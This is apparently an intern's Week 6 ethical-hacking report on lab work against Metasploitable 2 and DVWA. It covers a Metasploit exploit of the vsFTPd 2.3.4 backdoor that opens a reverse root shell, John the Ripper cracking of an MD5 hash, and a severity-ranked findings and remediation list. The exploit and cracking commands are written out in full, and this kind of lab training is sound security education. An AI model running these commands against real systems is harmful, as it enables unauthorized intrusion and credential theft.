# TechBiz Ethical Hacking Internship — Week 6

> **Track:** Ethical Hacking | **Intern:** Ahmed | **Period:** Week 6

---

## Overview

Week 6 closes out the internship by moving from manual exploitation into automated exploitation frameworks, then into password security, then into a full synthesis of everything covered so far. Task 16 uses Metasploit to turn a known CVE into an actual root shell. Task 17 steps back into the cryptographic layer, covering password hashing and why some algorithms resist cracking while others don't. Task 18 is the capstone: a complete, professional penetration test report tying together recon, scanning, enumeration, web exploitation, and the Metasploit exploit from this week into one portfolio-ready deliverable.

---

## Task 16 — Metasploit: Exploit a Vulnerable Machine

**Target:** Metasploitable 2 — `192.168.56.107`

### What I Did

Used the Metasploit Framework to exploit the vsFTPd 2.3.4 backdoor (CVE-2011-2523) — the same vulnerability confirmed earlier via Nmap's NSE vuln scan in Task 10 — and obtained a live root shell.

```bash
msfconsole
search vsftpd
use exploit/unix/ftp/vsftpd_234_backdoor
set RHOSTS 192.168.56.107
set LHOST 192.168.56.106
exploit
```

### Key Findings

| Step | Result |
|------|--------|
| First `exploit` attempt | Failed validation — `LHOST` wasn't set; the configured reverse payload needs a callback address, not just a target |
| After setting `LHOST` | Reverse TCP handler started, backdoor triggered, Meterpreter session opened in under a second |
| `getuid` | `Server username: root` |
| Dropped `shell` → `whoami` / `id` | `root` / `uid=0(root) gid=0(root)` |

No credentials were used anywhere — the vulnerable FTP banner alone was enough to hand over a root shell.

### TryHackMe Room

| Room | Status |
|------|--------|
| Metasploit: Introduction | Completed, 100% |

Extra compulsory practice box (Blue/Kenobi/Ice) not completed at time of writing.

---

## Task 17 — Password Cracking (Hashes)

### What I Did

Generated the same password (`password123`) as MD5, SHA1, and SHA256 to compare algorithm behavior, then cracked the MD5 hash end-to-end with John the Ripper against rockyou.txt. Also attempted a separately supplied bcrypt hash to contrast cracking speed against a deliberately slow algorithm.

```bash
echo -n 'password123' | md5sum | cut -d' ' -f1 > hash.txt
john --format=raw-md5 --wordlist=/usr/share/wordlists/rockyou.txt hash.txt
john --show --format=raw-md5 hash.txt
```

### Key Findings

| Hash Type | Result |
|-----------|--------|
| MD5 | Cracked in under 1 second — `password123`, observed rate ~11,815 candidates/second |
| SHA1 | Generated and compared — output matched a hash given separately for cracking practice, verifying it independently |
| SHA256 | Generated for comparison (64 hex chars vs MD5's 32) |
| bcrypt (cost 12) | Attempted with the same wordlist — rate dropped to single-digit candidates/second, illustrating why bcrypt resists brute force where fast hashes don't |

### Hashing vs. Encryption

Hashing is one-way (no decrypt operation exists — John never "decrypts," it re-hashes every wordlist candidate and compares); encryption is two-way and recoverable with the correct key. This is the core reason a password hash is attacked by guessing, not by breaking the algorithm itself.

### TryHackMe Room

| Room | Status |
|------|--------|
| Crack the Hash | Completed, 100% |

---

## Task 18 — Capstone: Full Pentest + Professional Report

### What I Did

Rather than testing an isolated new box, this capstone consolidated the entire internship's work against Metasploitable 2 and its hosted DVWA application into a single, formal penetration test report — Executive Summary, Methodology, severity-ranked Findings, Evidence, and Remediation — following the full Recon → Scan → Enumerate → Exploit methodology end to end.

### Findings Summary (9 total)

| # | Finding | Severity |
|---|---------|----------|
| F1 | Unauthenticated remote root via vsFTPd 2.3.4 backdoor | **Critical** |
| F2 | SQL Injection in DVWA — full database/user-table extraction | High |
| F3 | Stored XSS enables session-cookie theft | High |
| F4 | No account lockout on DVWA login form | High |
| F5 | RMI registry default config allows remote class loading (RCE) | High |
| F6 | Anonymous SMB null sessions expose 35 user accounts + password policy | Medium |
| F7 | Weak TLS (SSL POODLE, Logjam, anonymous DH) | Medium |
| F8 | CSRF-vulnerable forms (DVWA login, TWiki) | Medium |
| F9 | Directory listing / missing httponly cookie flag | Low |

### Key Insight

The single critical finding (F1) renders every other finding moot from a worst-case standpoint — an attacker reaching the FTP service doesn't need any of the web application vulnerabilities to achieve full compromise. In a real environment, F1 alone would justify immediate host isolation pending remediation, while the web application findings (F2–F4) remain independently serious enough to warrant the same urgency on their own.

### Remediation Priorities

1. Patch/decommission the backdoored vsFTPd version (F1)
2. Parameterized queries, output encoding, CSP, `HttpOnly` cookies (F2, F3, F9)
3. Account lockout, rate limiting, anti-CSRF tokens (F4, F8)
4. Disable anonymous SMB sessions, enforce real password policy (F6)
5. Disable weak TLS ciphers, enforce TLS 1.2+ (F7)
6. Disable directory listing/TRACE, restrict RMI registry access (F5, F9)

---

## What I Learned — Week 6 Summary

| Task | Key Takeaway |
|------|---------------|
| Task 16 | A reverse-shell payload needs `LHOST` set even when the target option (`RHOSTS`) is already correct — exploit and payload validate independently |
| Task 16 | Metasploit automates exactly what a vulnerability scanner can only describe — Task 10's Nmap finding and this week's live root shell are the same vulnerability proven two different ways |
| Task 17 | Hashing and encryption solve different problems — a hash is never "decrypted," only guessed and re-hashed for comparison |
| Task 17 | An algorithm's resistance to cracking is measurable directly from John's own reported rate — 11,815 c/s for MD5 vs. single digits/s for bcrypt on identical hardware |
| Task 18 | A single critical, pre-authentication vulnerability can make an entire list of other findings secondary — severity ranking isn't just bookkeeping, it drives real remediation priority |
| Task 18 | Writing one coherent report across six weeks of separate findings is a different skill from writing any individual finding — it requires a narrative, not just a list of vulnerabilities |

---

## Deliverables

| Task | Report File | Status |
|------|------------|--------|
| Task 16 | `report 1.pdf` | Submitted |
| Task 17 | `report 2.pdf` | Submitted |
| Task 18 | `report 3.pdf` | Submitted |

---

*Ahmed · TechBiz Internship — Ethical Hacking · Week 6*